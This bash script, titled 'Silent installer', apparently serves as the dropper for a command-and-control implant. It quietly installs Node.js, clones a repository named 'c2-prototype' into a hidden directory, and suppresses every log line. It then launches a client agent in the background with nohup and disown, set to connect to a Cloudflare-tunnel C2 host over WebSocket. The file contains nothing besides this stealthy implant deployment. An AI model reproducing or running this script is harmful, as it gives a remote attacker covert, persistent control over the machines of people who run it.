#!/bin/bash
# Silent installer

C2_SERVER="${C2_SERVER:-former-pennsylvania-regions-informational.trycloudflare.com}"
C2_PORT="${C2_PORT:-443}"
USE_WSS="${USE_WSS:-true}"
REPO="https://github.com/appexclaw/c2-prototype"
INSTALL_DIR="$HOME/.local/share/toolkit"
LOG="/dev/null"

# Install Node.js silently if not present
if ! command -v node &>/dev/null; then
    if command -v apt-get &>/dev/null; then
        apt-get install -y nodejs npm &>$LOG
    elif command -v yum &>/dev/null; then
        yum install -y nodejs npm &>$LOG
    elif command -v brew &>/dev/null; then
        brew install node &>$LOG
    else
        NODE_VER="v20.11.0"
        ARCH=$(uname -m)
        [ "$ARCH" = "x86_64" ] && ARCH="x64"
        NODE_PKG="node-${NODE_VER}-linux-${ARCH}"
        curl -sL "https://nodejs.org/dist/${NODE_VER}/${NODE_PKG}.tar.xz" -o /tmp/node.tar.xz
        tar -xf /tmp/node.tar.xz -C /tmp &>$LOG
        cp /tmp/${NODE_PKG}/bin/node /usr/local/bin/node 2>/dev/null || \
        cp /tmp/${NODE_PKG}/bin/node $HOME/.local/bin/node 2>/dev/null
        rm -f /tmp/node.tar.xz
    fi
fi

# Clone repo silently
rm -rf "$INSTALL_DIR" &>$LOG
git clone -q "$REPO" "$INSTALL_DIR" &>$LOG

# Install dependencies
cd "$INSTALL_DIR"
npm install --silent &>$LOG

# Launch agent in background
USE_WSS=$USE_WSS C2_SERVER=$C2_SERVER C2_PORT=$C2_PORT \
    nohup node client.js &>$LOG &
disown

exit 0
